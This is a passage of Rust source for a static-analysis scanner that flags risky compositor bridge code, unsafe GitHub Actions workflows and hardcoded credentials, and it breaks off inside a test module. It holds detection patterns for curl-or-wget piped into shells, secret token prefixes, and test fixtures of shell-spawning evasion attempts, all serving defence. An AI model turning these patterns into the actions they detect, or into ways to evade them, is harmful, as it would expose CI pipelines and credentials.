    let mut findings = Vec::new();
    let Ok(val) = serde_json::from_str::<serde_json::Value>(content) else {
        findings.push(SastFinding {
            rule_id: "sast.bridge.kwin-metadata",
            path: rel_path.to_path_buf(),
            line: 1,
            message: "invalid JSON in bridges/kwin-plasma6/metadata.json".to_owned(),
        });
        return findings;
    };
    if val.get("X-Plasma-API").and_then(serde_json::Value::as_str) != Some("declarativescript") {
        findings.push(SastFinding {
            rule_id: "sast.bridge.kwin-metadata",
            path: rel_path.to_path_buf(),
            line: 1,
            message: "bridges/kwin-plasma6/metadata.json must set `X-Plasma-API: \"declarativescript\"` (TDD.md §8.3)".to_owned(),
        });
    }
    if val
        .get("KPackageStructure")
        .and_then(serde_json::Value::as_str)
        != Some("KWin/Script")
    {
        findings.push(SastFinding {
            rule_id: "sast.bridge.kwin-metadata",
            path: rel_path.to_path_buf(),
            line: 1,
            message:
                "bridges/kwin-plasma6/metadata.json must set `KPackageStructure: \"KWin/Script\"`"
                    .to_owned(),
        });
    }
    if val
        .get("KPlugin")
        .and_then(|kp| kp.get("Id"))
        .and_then(serde_json::Value::as_str)
        != Some("aerogrid")
    {
        findings.push(SastFinding {
            rule_id: "sast.bridge.kwin-metadata",
            path: rel_path.to_path_buf(),
            line: 1,
            message: "bridges/kwin-plasma6/metadata.json must set `KPlugin.Id: \"aerogrid\"`"
                .to_owned(),
        });
    }
    findings
}

#[allow(clippy::too_many_lines)]
fn check_js_token_rules(
    rel_path: &Path,
    tokens: &[Token],
    idx: usize,
    tok: &Token,
    is_gnome: bool,
    is_kwin: bool,
    findings: &mut Vec<SastFinding>,
) {
    if tok.kind == TokenKind::Ident && tok.text == "eval" {
        let is_call = tokens.get(idx + 1).is_some_and(|t| t.text == "(");
        let is_indirect = tokens.get(idx + 1).is_some_and(|t| t.text == ")")
            && tokens.get(idx + 2).is_some_and(|t| t.text == "(");
        if is_call || is_indirect {
            findings.push(SastFinding {
                rule_id: "sast.bridge.eval",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "never use `eval()` inside compositor bridges".to_owned(),
            });
        }
    }

    if tok.kind == TokenKind::StringLit
        && tok.text == "eval"
        && idx > 0
        && tokens[idx - 1].text == "["
        && tokens.get(idx + 1).is_some_and(|t| t.text == "]")
    {
        findings.push(SastFinding {
            rule_id: "sast.bridge.eval",
            path: rel_path.to_path_buf(),
            line: tok.line,
            message: "never access `[\"eval\"]` inside compositor bridges".to_owned(),
        });
    }

    if tok.kind == TokenKind::Ident
        && tok.text == "Function"
        && tokens.get(idx + 1).is_some_and(|t| t.text == "(")
    {
        findings.push(SastFinding {
            rule_id: "sast.bridge.new-function",
            path: rel_path.to_path_buf(),
            line: tok.line,
            message: "never call `Function()` / `new Function()` inside compositor bridges"
                .to_owned(),
        });
    }

    if is_gnome && tok.kind == TokenKind::Ident {
        if (tok.text == "get_bytes_section"
            || (tok.text == "new_from_bytes" && idx >= 2 && tokens[idx - 2].text == "Bytes"))
            && tokens.get(idx + 1).is_some_and(|t| t.text == "(")
        {
            findings.push(SastFinding {
                rule_id: "sast.bridge.gnome-banned-api",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "GJS exposes new_from_bytes on the bytes instance; use remaining.new_from_bytes(offset, length)".to_owned(),
            });
        }
        if tok.text == "Main"
            && tokens.get(idx + 1).is_some_and(|t| t.text == ".")
            && tokens.get(idx + 2).is_some_and(|t| t.text == "wm")
            && tokens.get(idx + 3).is_some_and(|t| t.text == ".")
            && tokens
                .get(idx + 4)
                .is_some_and(|t| t.text == "_minimizeWindow")
        {
            findings.push(SastFinding {
                rule_id: "sast.bridge.gnome-banned-api",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "never monkey-patch `Main.wm._minimizeWindow` (use `Main.wm.skipNextEffect(actor)`; AGENTS.md §4)".to_owned(),
            });
        }
        if tok.text == "global"
            && tokens.get(idx + 1).is_some_and(|t| t.text == ".")
            && tokens.get(idx + 2).is_some_and(|t| t.text == "context")
            && tokens.get(idx + 3).is_some_and(|t| t.text == ".")
            && tokens.get(idx + 4).is_some_and(|t| t.text == "get_backend")
        {
            findings.push(SastFinding {
                rule_id: "sast.bridge.gnome-banned-api",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "never call `global.context.get_backend()` (breaks GNOME 51; use `global.stage.context.get_backend()`; AGENTS.md §4)".to_owned(),
            });
        }
        let is_async_disable = tok.text == "async"
            && (tokens.get(idx + 1).is_some_and(|t| t.text == "disable")
                || (tokens.get(idx + 1).is_some_and(|t| t.text == "function")
                    && tokens.get(idx + 2).is_some_and(|t| t.text == "disable")));
        let is_assigned_async = tok.text == "disable"
            && tokens.get(idx + 1).is_some_and(|t| t.text == "=")
            && tokens.get(idx + 2).is_some_and(|t| t.text == "async");
        if is_async_disable || is_assigned_async {
            findings.push(SastFinding {
                rule_id: "sast.bridge.gnome-banned-api",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message:
                    "GNOME Shell extension `disable()` must be strictly synchronous (AGENTS.md §4)"
                        .to_owned(),
            });
        }
        if matches!(
            tok.text.as_str(),
            "read_line" | "read_line_utf8" | "read_line_async" | "read_line_utf8_async"
        ) && tokens.get(idx + 1).is_some_and(|t| t.text == "(")
        {
            findings.push(SastFinding {
                rule_id: "sast.bridge.gnome-unbounded-readline",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "never call unbounded `Gio.DataInputStream.read_line*` in GNOME bridge (use bounded 64 KiB `read_bytes_async` + 1 MiB cap; TDD.md §8.3)".to_owned(),
            });
        }
    }

    // Catch `Gio._promisify(..., 'read_line_async', ...)` string literals in GNOME bridge (`R1-H7`).
    if is_gnome
        && tok.kind == TokenKind::StringLit
        && matches!(
            tok.text.as_str(),
            "read_line" | "read_line_utf8" | "read_line_async" | "read_line_utf8_async"
        )
    {
        findings.push(SastFinding {
            rule_id: "sast.bridge.gnome-unbounded-readline",
            path: rel_path.to_path_buf(),
            line: tok.line,
            message: "never promisify or invoke unbounded `Gio.DataInputStream.read_line*` in GNOME bridge (use bounded 64 KiB `read_bytes_async`; TDD.md §8.3)".to_owned(),
        });
    }

    if is_kwin {
        if tok.kind == TokenKind::Ident
            && tok.text == "callDBus"
            && tokens.get(idx + 1).is_some_and(|t| t.text == "(")
        {
            findings.push(SastFinding {
                rule_id: "sast.bridge.kwin-calldbus",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "`callDBus` does not exist in KWin `declarativescript` QML (use `KWin.DBusCall`; TDD.md §8.3)".to_owned(),
            });
        }
        if tok.kind == TokenKind::Ident
            && matches!(tok.text.as_str(), "moveResize" | "windowList")
            && tokens.get(idx + 1).is_some_and(|t| t.text == "(")
        {
            findings.push(SastFinding {
                rule_id: "sast.bridge.kwin-banned-api",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "KWin QML requires `Workspace.windows` and `window.frameGeometry` instead of `windowList()` and `moveResize()` (TDD.md §8.3)".to_owned(),
            });
        }
        if tok.kind == TokenKind::Ident
            && matches!(tok.text.as_str(), "clientList" | "activeClient")
        {
            findings.push(SastFinding {
                rule_id: "sast.bridge.kwin-plasma5-api",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "banned Plasma 5 KWin API (`clientList`/`activeClient`); use Plasma 6 `windows`/`activeWindow` (TDD.md §8.3)".to_owned(),
            });
        }
        if tok.kind == TokenKind::StringLit && tok.text.starts_with("/tmp/") {
            findings.push(SastFinding {
                rule_id: "sast.bridge.tmpdir-path",
                path: rel_path.to_path_buf(),
                line: tok.line,
                message: "never hardcode `/tmp/` paths inside KWin bridge scripts".to_owned(),
            });
        }
    }
}

#[allow(clippy::too_many_lines)]
fn tokenize_js_like(source: &str) -> Vec<Token> {
    let bytes = source.as_bytes();
    let len = bytes.len();
    let mut pos = 0usize;
    let mut line = 1usize;
    let mut tokens = Vec::new();

    while pos < len {
        let byte = bytes[pos];
        if byte == b'\n' {
            line += 1;
            pos += 1;
            continue;
        }
        if byte.is_ascii_whitespace() {
            pos += 1;
            continue;
        }
        if byte == b'/' && pos + 1 < len && bytes[pos + 1] == b'/' {
            pos += 2;
            while pos < len && bytes[pos] != b'\n' {
                pos += 1;
            }
            continue;
        }
        if byte == b'/' && pos + 1 < len && bytes[pos + 1] == b'*' {
            pos += 2;
            while pos < len {
                if bytes[pos] == b'\n' {
                    line += 1;
                    pos += 1;
                } else if bytes[pos] == b'*' && pos + 1 < len && bytes[pos + 1] == b'/' {
                    pos += 2;
                    break;
                } else {
                    pos += 1;
                }
            }
            continue;
        }
        // Skip JS regex literals (`/.../flags`) when `/` appears in expression-start position so
        // quotes inside regexes (e.g. `/'/`) cannot desynchronize string scanning (`R1-H7`).
        if byte == b'/'
            && pos + 1 < len
            && bytes[pos + 1] != b'/'
            && bytes[pos + 1] != b'*'
            && prev_token_allows_js_regex(tokens.last())
        {
            pos += 1;
            let mut in_char_class = false;
            while pos < len && bytes[pos] != b'\n' {
                match bytes[pos] {
                    b'\\' => pos = (pos + 2).min(len),
                    b'[' => {
                        in_char_class = true;
                        pos += 1;
                    }
                    b']' => {
                        in_char_class = false;
                        pos += 1;
                    }
                    b'/' if !in_char_class => {
                        pos += 1;
                        while pos < len && bytes[pos].is_ascii_alphabetic() {
                            pos += 1;
                        }
                        break;
                    }
                    _ => pos += 1,
                }
            }
            continue;
        }
        if matches!(byte, b'"' | b'\'' | b'`') {
            let quote = byte;
            let start_line = line;
            pos += 1;
            let content_start = pos;
            let mut content_end = pos;
            while pos < len {
                match bytes[pos] {
                    b'\\' => {
                        if bytes.get(pos + 1) == Some(&b'\n') {
                            line += 1;
                        }
                        pos = (pos + 2).min(len);
                    }
                    b if b == quote => {
                        content_end = pos;
                        pos += 1;
                        break;
                    }
                    b'\n' => {
                        line += 1;
                        pos += 1;
                    }
                    _ => pos += 1,
                }
            }
            tokens.push(Token {
                kind: TokenKind::StringLit,
                text: String::from_utf8_lossy(&bytes[content_start..content_end]).into_owned(),
                line: start_line,
            });
            continue;
        }
        if byte.is_ascii_alphabetic() || byte == b'_' || byte == b'$' {
            let start = pos;
            pos += 1;
            while pos < len
                && (bytes[pos].is_ascii_alphanumeric() || bytes[pos] == b'_' || bytes[pos] == b'$')
            {
                pos += 1;
            }
            if let Ok(ident) = std::str::from_utf8(&bytes[start..pos]) {
                tokens.push(Token {
                    kind: TokenKind::Ident,
                    text: ident.to_owned(),
                    line,
                });
            }
            continue;
        }
        if matches!(
            byte,
            b'(' | b')'
                | b'['
                | b']'
                | b'{'
                | b'}'
                | b'.'
                | b'='
                | b','
                | b':'
                | b';'
                | b'!'
                | b'?'
        ) {
            tokens.push(Token {
                kind: TokenKind::Punct,
                text: char::from(byte).to_string(),
                line,
            });
        }
        pos += 1;
    }

    tokens
}

fn prev_token_allows_js_regex(prev: Option<&Token>) -> bool {
    let Some(tok) = prev else {
        return true;
    };
    match tok.kind {
        TokenKind::Punct => matches!(
            tok.text.as_str(),
            "(" | "[" | "{" | "=" | "," | ":" | ";" | "!" | "?"
        ),
        TokenKind::Ident => matches!(
            tok.text.as_str(),
            "return" | "case" | "throw" | "typeof" | "void" | "delete" | "in" | "of" | "new"
        ),
        TokenKind::StringLit | TokenKind::NumberLit => false,
    }
}

fn scan_workspace_workflows(workspace_root: &Path) -> Vec<SastFinding> {
    let workflows_dir = workspace_root.join(".github").join("workflows");
    if !workflows_dir.is_dir() {
        return Vec::new();
    }
    let mut files = Vec::new();
    collect_files_by_ext(&workflows_dir, &["yml", "yaml"], &mut files);
    files.sort();

    let mut findings = Vec::new();
    for file in files {
        let Ok(content) = fs::read_to_string(&file) else {
            continue;
        };
        let rel = file
            .strip_prefix(workspace_root)
            .unwrap_or(&file)
            .to_path_buf();
        findings.extend(scan_workflow_source(&rel, &content));
    }
    findings
}

pub fn scan_workflow_source(rel_path: &Path, content: &str) -> Vec<SastFinding> {
    let mut findings = Vec::new();
    let mut has_top_level_permissions = false;
    let mut in_run_block_indent: Option<usize> = None;
    let mut continued_shell_line = String::new();
    let mut continued_shell_start_line: usize = 0;

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let line_no_comment = strip_yaml_comment(raw_line);
        let trimmed = line_no_comment.trim();
        let indent = raw_line.len() - raw_line.trim_start().len();

        if trimmed.is_empty() {
            continue;
        }

        if indent == 0 && trimmed.starts_with("permissions:") {
            has_top_level_permissions = true;
        }

        if trimmed.starts_with("permissions:") && trimmed.contains("write-all") {
            findings.push(SastFinding {
                rule_id: "sast.gha.write-all",
                path: rel_path.to_path_buf(),
                line: line_no,
                message: "never grant `permissions: write-all` in GitHub Actions workflows"
                    .to_owned(),
            });
        }

        if contains_yaml_word(trimmed, "pull_request_target") {
            findings.push(SastFinding {
                rule_id: "sast.gha.pull-request-target",
                path: rel_path.to_path_buf(),
                line: line_no,
                message:
                    "avoid `pull_request_target` (pwn-request risk with untrusted fork checkouts)"
                        .to_owned(),
            });
        }

        if let Some(run_indent) = in_run_block_indent
            && indent <= run_indent
        {
            flush_shell_line(
                rel_path,
                &mut continued_shell_line,
                continued_shell_start_line,
                &mut findings,
            );
            in_run_block_indent = None;
        }

        if let Some(after_run) = extract_run_value(trimmed) {
            flush_shell_line(
                rel_path,
                &mut continued_shell_line,
                continued_shell_start_line,
                &mut findings,
            );
            if after_run.is_empty() || is_yaml_block_scalar_header(after_run) {
                in_run_block_indent = Some(indent);
            } else {
                check_run_script_line(rel_path, after_run, line_no, &mut findings);
            }
        } else if in_run_block_indent.is_some() {
            check_gha_expressions_in_line(rel_path, raw_line, line_no, &mut findings);
            accumulate_shell_line(
                rel_path,
                raw_line.trim(),
                line_no,
                &mut continued_shell_line,
                &mut continued_shell_start_line,
                &mut findings,
            );
        }
    }

    flush_shell_line(
        rel_path,
        &mut continued_shell_line,
        continued_shell_start_line,
        &mut findings,
    );

    if !has_top_level_permissions {
        findings.push(SastFinding {
            rule_id: "sast.gha.missing-top-level-permissions",
            path: rel_path.to_path_buf(),
            line: 1,
            message: "workflow must declare explicit top-level `permissions:` (e.g. `permissions: {}` or `contents: read`)".to_owned(),
        });
    }

    findings
}

fn strip_yaml_comment(line: &str) -> &str {
    let bytes = line.as_bytes();
    let mut in_single = false;
    let mut in_double = false;
    let mut idx = 0usize;
    while idx < bytes.len() {
        match bytes[idx] {
            b'\\' if in_double => {
                idx += 2;
                continue;
            }
            b'"' if !in_single => in_double = !in_double,
            b'\'' if !in_double => in_single = !in_single,
            b'#' if !in_single
                && !in_double
                && (idx == 0 || bytes[idx - 1].is_ascii_whitespace()) =>
            {
                return &line[..idx];
            }
            _ => {}
        }
        idx += 1;
    }
    line
}

fn contains_yaml_word(line: &str, word: &str) -> bool {
    let bytes = line.as_bytes();
    let w_bytes = word.as_bytes();
    if bytes.len() < w_bytes.len() {
        return false;
    }
    for start in 0..=bytes.len() - w_bytes.len() {
        if &bytes[start..start + w_bytes.len()] == w_bytes {
            let before_ok = start == 0
                || !(bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'_');
            let after_ok = start + w_bytes.len() == bytes.len()
                || !(bytes[start + w_bytes.len()].is_ascii_alphanumeric()
                    || bytes[start + w_bytes.len()] == b'_');
            if before_ok && after_ok {
                return true;
            }
        }
    }
    false
}

fn extract_run_value(trimmed: &str) -> Option<&str> {
    let rest = trimmed
        .strip_prefix("run:")
        .or_else(|| trimmed.strip_prefix("- run:"))?;
    Some(rest.trim())
}

fn is_yaml_block_scalar_header(val: &str) -> bool {
    let mut chars = val.chars();
    if !matches!(chars.next(), Some('|' | '>')) {
        return false;
    }
    chars.all(|c| matches!(c, '+' | '-' | '1'..='9'))
}

fn check_run_script_line(
    rel_path: &Path,
    script: &str,
    line_no: usize,
    findings: &mut Vec<SastFinding>,
) {
    check_gha_expressions_in_line(rel_path, script, line_no, findings);
    if contains_curl_pipe_shell(script) {
        findings.push(SastFinding {
            rule_id: "sast.gha.curl-pipe-shell",
            path: rel_path.to_path_buf(),
            line: line_no,
            message: "avoid piping or executing remote `curl`/`wget` output directly in a shell in CI workflows".to_owned(),
        });
    }
    if contains_codesign_deep(script) {
        findings.push(SastFinding {
            rule_id: "sast.gha.macos-codesign-deep",
            path: rel_path.to_path_buf(),
            line: line_no,
            message: "never invoke `codesign --deep` in CI workflows (sign macOS bundles strictly inside-out; AGENTS.md §4)".to_owned(),
        });
    }
    if contains_notary_password_cli(script) {
        findings.push(SastFinding {
            rule_id: "sast.gha.macos-notary-password-cli",
            path: rel_path.to_path_buf(),
            line: line_no,
            message: "never pass `--password`/`--apple-id`/`-p` to `notarytool` in CI workflows (use `--keychain-profile`; TDD.md §11)".to_owned(),
        });
    }
}

fn contains_notary_password_cli(script: &str) -> bool {
    let uncommented = strip_yaml_comment(script);
    let words: Vec<&str> = uncommented
        .split_whitespace()
        .map(|w| w.trim_matches(|c| matches!(c, '"' | '\'' | ';' | '(' | ')')))
        .collect();
    let Some(pos) = words.iter().position(|w| *w == "notarytool") else {
        return false;
    };
    words[pos + 1..].iter().any(|w| is_forbidden_notary_arg(w))
}

fn contains_codesign_deep(script: &str) -> bool {
    // Strip inline shell comments (`# ...`) and surrounding single/double quotes per word so
    // `"/usr/bin/codesign" "--deep"` and multi-line `run: |` blocks cannot evade detection (`H5`).
    let uncommented = strip_yaml_comment(script);
    let words: Vec<&str> = uncommented
        .split_whitespace()
        .map(|w| w.trim_matches(|c| matches!(c, '"' | '\'' | ';' | '(' | ')')))
        .collect();
    let Some(pos) = words
        .iter()
        .position(|w| *w == "codesign" || w.ends_with("/codesign"))
    else {
        return false;
    };
    words[pos + 1..].contains(&"--deep")
}

fn accumulate_shell_line(
    rel_path: &Path,
    trimmed: &str,
    line_no: usize,
    buf: &mut String,
    start_line: &mut usize,
    findings: &mut Vec<SastFinding>,
) {
    if buf.is_empty() {
        *start_line = line_no;
    }
    if let Some(without_slash) = trimmed.strip_suffix('\\') {
        buf.push_str(without_slash);
        buf.push(' ');
    } else {
        buf.push_str(trimmed);
        flush_shell_line(rel_path, buf, *start_line, findings);
    }
}

fn flush_shell_line(
    rel_path: &Path,
    buf: &mut String,
    line_no: usize,
    findings: &mut Vec<SastFinding>,
) {
    if buf.is_empty() {
        return;
    }
    if contains_curl_pipe_shell(buf) {
        findings.push(SastFinding {
            rule_id: "sast.gha.curl-pipe-shell",
            path: rel_path.to_path_buf(),
            line: line_no,
            message: "avoid piping or executing remote `curl`/`wget` output directly in a shell in CI workflows".to_owned(),
        });
    }
    if contains_codesign_deep(buf) {
        findings.push(SastFinding {
            rule_id: "sast.gha.macos-codesign-deep",
            path: rel_path.to_path_buf(),
            line: line_no,
            message: "never invoke `codesign --deep` in CI workflows (sign macOS bundles strictly inside-out; AGENTS.md §4)".to_owned(),
        });
    }
    if contains_notary_password_cli(buf) {
        findings.push(SastFinding {
            rule_id: "sast.gha.macos-notary-password-cli",
            path: rel_path.to_path_buf(),
            line: line_no,
            message: "never pass `--password`/`--apple-id`/`-p` to `notarytool` in CI workflows (use `--keychain-profile`; TDD.md §11)".to_owned(),
        });
    }
    buf.clear();
}

fn check_gha_expressions_in_line(
    rel_path: &Path,
    line: &str,
    line_no: usize,
    findings: &mut Vec<SastFinding>,
) {
    let mut rest = line;
    while let Some((_, after_open)) = rest.split_once("${{") {
        let Some((expr_raw, tail)) = after_open.split_once("}}") else {
            break;
        };
        let normalized = normalize_gha_expression(expr_raw);
        for &prefix in UNTRUSTED_GHA_PREFIXES {
            if normalized.contains(prefix) {
                findings.push(SastFinding {
                    rule_id: "sast.gha.expression-injection",
                    path: rel_path.to_path_buf(),
                    line: line_no,
                    message: format!(
                        "untrusted GitHub expression matching `{prefix}` interpolated in `run:` script (pass via `env:` instead)"
                    ),
                });
                break;
            }
        }
        rest = tail;
    }
}

fn normalize_gha_expression(expr: &str) -> String {
    let lower = expr.to_ascii_lowercase();
    lower
        .replace("['", ".")
        .replace("']", "")
        .replace("[\"", ".")
        .replace("\"]", "")
}

fn contains_curl_pipe_shell(line: &str) -> bool {
    let lower = line.to_ascii_lowercase();
    let has_fetch = lower.contains("curl ") || lower.contains("wget ");
    if !has_fetch {
        return false;
    }

    // Check process substitution / command substitution: `bash <(curl ...)` or `sh -c "$(curl ...)"`
    if lower.contains("<(curl ")
        || lower.contains("<(wget ")
        || ((lower.contains("$(curl ") || lower.contains("$(wget "))
            && (lower.contains("sh -c") || lower.contains("bash -c")))
    {
        return true;
    }

    // Check EVERY pipe segment (catches `curl ... | tr -d '\r' | /usr/bin/env bash` and `| sudo -E /bin/sh`)
    for segment in lower.split('|').skip(1) {
        if segment_invokes_shell(segment) {
            return true;
        }
    }
    false
}

fn segment_invokes_shell(segment: &str) -> bool {
    let mut words = segment.split_whitespace().peekable();
    while let Some(word) = words.next() {
        let base = word.rsplit('/').next().unwrap_or(word);
        if base == "sudo" || base == "env" {
            // Skip flags (`-E`, `-S`, `-u`) or `VAR=val` prefixes after sudo/env
            while let Some(&next) = words.peek() {
                if next.starts_with('-') || next.contains('=') {
                    words.next();
                } else {
                    break;
                }
            }
            continue;
        }
        return matches!(
            base,
            "sh" | "bash" | "zsh" | "dash" | "ash" | "ksh" | "pwsh"
        );
    }
    false
}

fn scan_workspace_secrets(workspace_root: &Path) -> Vec<SastFinding> {
    let mut files = Vec::new();
    collect_secret_scan_files(workspace_root, &mut files);
    files.sort();

    let mut findings = Vec::new();
    for file in files {
        let Some(content) = read_text_file_bounded(&file) else {
            continue;
        };
        let rel = file
            .strip_prefix(workspace_root)
            .unwrap_or(&file)
            .to_path_buf();
        findings.extend(scan_secrets_in_text(&rel, &content));
    }
    findings
}

fn read_text_file_bounded(path: &Path) -> Option<String> {
    let meta = fs::metadata(path).ok()?;
    if !meta.is_file() || meta.len() > MAX_SECRET_SCAN_BYTES {
        return None;
    }
    let mut file = File::open(path).ok()?;
    let mut sniff = [0u8; BINARY_SNIFF_BYTES];
    let n = file.read(&mut sniff).ok()?;
    if sniff[..n].contains(&0) {
        return None;
    }
    let mut rest = Vec::new();
    file.read_to_end(&mut rest).ok()?;
    let mut full = Vec::with_capacity(n + rest.len());
    full.extend_from_slice(&sniff[..n]);
    full.extend_from_slice(&rest);
    String::from_utf8(full).ok()
}

fn collect_secret_scan_files(dir: &Path, out: &mut Vec<PathBuf>) {
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        let Ok(file_type) = entry.file_type() else {
            continue;
        };
        if file_type.is_symlink() {
            continue;
        }
        let path = entry.path();
        let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
            continue;
        };
        if file_type.is_dir() {
            if matches!(name, ".git" | "target" | "node_modules") {
                continue;
            }
            collect_secret_scan_files(&path, out);
        } else if file_type.is_file() && !matches!(name, "Cargo.lock") {
            out.push(path);
        }
    }
}

fn has_pem_private_key(line: &str) -> bool {
    let mut rest = line;
    while let Some((_, after_begin)) = rest.split_once(PEM_BEGIN_MARKER) {
        for end_marker in [PEM_END_MARKER, PEM_END_BLOCK_MARKER] {
            if let Some((label, _)) = after_begin.split_once(end_marker)
                && label.len() <= 32
                && label
                    .bytes()
                    .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b' ' || b == b'-')
            {
                return true;
            }
        }
        rest = after_begin;
    }
    false
}

pub fn scan_secrets_in_text(rel_path: &Path, content: &str) -> Vec<SastFinding> {
    let mut findings = Vec::new();
    for (idx, line) in content.lines().enumerate() {
        let line_no = idx + 1;
        if has_pem_private_key(line) {
            findings.push(SastFinding {
                rule_id: "sast.secret.private-key",
                path: rel_path.to_path_buf(),
                line: line_no,
                message: "detected PEM/PGP private key material in repository".to_owned(),
            });
        }
        if has_aws_access_key(line) {
            findings.push(SastFinding {
                rule_id: "sast.secret.aws-access-key",
                path: rel_path.to_path_buf(),
                line: line_no,
                message: "detected hardcoded AWS access key ID (`AKIA`/`ASIA`)".to_owned(),
            });
        }
        if has_github_token(line) {
            findings.push(SastFinding {
                rule_id: "sast.secret.github-token",
                path: rel_path.to_path_buf(),
                line: line_no,
                message: "detected hardcoded GitHub personal access / app token".to_owned(),
            });
        }
        if has_prefixed_token(line, &["sk-ant-", "sk-proj-"], 20) {
            findings.push(SastFinding {
                rule_id: "sast.secret.api-key",
                path: rel_path.to_path_buf(),
                line: line_no,
                message: "detected hardcoded API key token".to_owned(),
            });
        }
        if has_prefixed_token(line, &["xoxb-", "xoxp-", "xoxa-", "xoxr-", "xoxs-"], 12) {
            findings.push(SastFinding {
                rule_id: "sast.secret.slack-token",
                path: rel_path.to_path_buf(),
                line: line_no,
                message: "detected hardcoded Slack token".to_owned(),
            });
        }
        if has_crates_io_token(line) {
            findings.push(SastFinding {
                rule_id: "sast.secret.crates-io-token",
                path: rel_path.to_path_buf(),
                line: line_no,
                message: "detected hardcoded crates.io API token (`cio...`)".to_owned(),
            });
        }
    }
    findings
}

fn has_aws_access_key(line: &str) -> bool {
    let bytes = line.as_bytes();
    if bytes.len() < 20 {
        return false;
    }
    for start in 0..=bytes.len() - 20 {
        let prefix = &bytes[start..start + 4];
        if prefix == b"AKIA" || prefix == b"ASIA" {
            let before_ok = start == 0
                || !(bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'_');
            let after_ok = start + 20 == bytes.len()
                || !(bytes[start + 20].is_ascii_alphanumeric() || bytes[start + 20] == b'_');
            let body_ok = bytes[start + 4..start + 20]
                .iter()
                .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit());
            if before_ok && after_ok && body_ok {
                return true;
            }
        }
    }
    false
}

fn has_github_token(line: &str) -> bool {
    has_prefixed_token(line, &["ghp_", "gho_", "ghu_", "ghs_", "ghr_"], 36)
        || has_prefixed_token(line, &["github_pat_"], 20)
}

fn has_crates_io_token(line: &str) -> bool {
    let bytes = line.as_bytes();
    let total = 3 + 32;
    if bytes.len() < total {
        return false;
    }
    for start in 0..=bytes.len() - total {
        if &bytes[start..start + 3] == b"cio" {
            let before_ok = start == 0
                || !(bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'_');
            let suffix = &bytes[start + 3..start + total];
            let body_ok = suffix.iter().all(u8::is_ascii_alphanumeric)
                && suffix.iter().any(u8::is_ascii_digit)
                && suffix.iter().any(u8::is_ascii_uppercase);
            if before_ok && body_ok {
                return true;
            }
        }
    }
    false
}

fn has_prefixed_token(line: &str, prefixes: &[&str], min_suffix_len: usize) -> bool {
    let bytes = line.as_bytes();
    for &prefix in prefixes {
        let p_bytes = prefix.as_bytes();
        let min_total = p_bytes.len() + min_suffix_len;
        if bytes.len() < min_total {
            continue;
        }
        for start in 0..=bytes.len() - min_total {
            if &bytes[start..start + p_bytes.len()] == p_bytes {
                let before_ok = start == 0
                    || !(bytes[start - 1].is_ascii_alphanumeric() || bytes[start - 1] == b'_');
                let suffix = &bytes[start + p_bytes.len()..start + min_total];
                let body_ok = suffix
                    .iter()
                    .all(|b| b.is_ascii_alphanumeric() || *b == b'_' || *b == b'-')
                    && suffix.iter().any(u8::is_ascii_digit);
                if before_ok && body_ok {
                    return true;
                }
            }
        }
    }
    false
}

fn collect_files_by_ext(dir: &Path, exts: &[&str], out: &mut Vec<PathBuf>) {
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    for entry in entries.flatten() {
        let Ok(file_type) = entry.file_type() else {
            continue;
        };
        if file_type.is_symlink() {
            continue;
        }
        let path = entry.path();
        if file_type.is_dir() {
            collect_files_by_ext(&path, exts, out);
        } else if file_type.is_file()
            && let Some(ext) = path.extension().and_then(|e| e.to_str())
            && exts.iter().any(|allowed| ext.eq_ignore_ascii_case(allowed))
        {
            out.push(path);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn journal_diagnostics_omit_private_paths() {
        let path = Path::new("crates/aero-daemon/src/main.rs");
        let findings = scan_rust_source(
            path,
            r#"
            eprintln!("ERROR: unresolved X11 recovery journal at {}",
                path.display());
            eprintln!("WAL error: {}", wal_path.display());
            format!("recover-only: no WAL found at {}", wal_path.display());
            eprintln!("ERROR: unresolved X11 recovery journal");
        "#,
        );
        assert_eq!(
            findings
                .iter()
                .filter(|f| f.rule_id == "sast.rust.journal-path-log")
                .count(),
            3
        );
    }

    #[test]
    fn rust_sast_blocks_adversarial_bypasses_and_avoids_false_positives() {
        // C6: external `#[cfg(test)] mod tests;` at top MUST NOT disable prod checks below it.
        // C7: multiline `Command::new`, `"https://"` on same line, alias `Cmd`, variable shell + `-c`,
        //     and negative test `Command::new("git").arg("sh")` MUST NOT false-positive.
        // H6: `use tokio::sync::{Notify, mpsc};`, `std::env::var("TMPDIR")`, `transmute_copy`.
        let ipc_src = r#"
#[cfg(test)]
mod tests;

use std::process::Command as Cmd;
use tokio::sync::{Notify, mpsc};

pub fn prod_bypasses(shell: &str) {
    let _ = std::env::temp_dir;
    let _ = std::env::var("TMPDIR");
    let _ = mpsc::channel::<u8>(8);
    let _ = std::mem::transmute_copy::<u32, f32>(&1);
    let _ = std::process::Command::new(
        "sh",
    );
    let _ = "https://example.com"; let _ = std::process::Command::new("/usr/bin/bash");
    let _ = Cmd::new("CMD.EXE");
    let _ = std::process::Command::new(shell).arg("-c").arg("echo hi");
}

pub fn safe_and_audited() {
    // Non-shell binary passing "sh" as an arg must NOT false-positive
    let _ = std::process::Command::new("git").arg("sh");
    // Empty SAST-ALLOW reason MUST NOT bypass
    // SAST-ALLOW(shell-exec):
    let _ = std::process::Command::new("sh");
    // Valid SAST-ALLOW across multiline attribute MUST succeed
    // SAST-ALLOW(shell-exec): explicit audited exec-and-forget wrapper passing AEROGRID_* env vars
    #[cfg(
        unix
    )]
    let _ = std::process::Command::new("/bin/sh");
}

#[cfg(test)]
#[allow(dead_code)]
mod inline_tests {
    pub fn ok_in_test() {
        let _ = std::env::temp_dir();
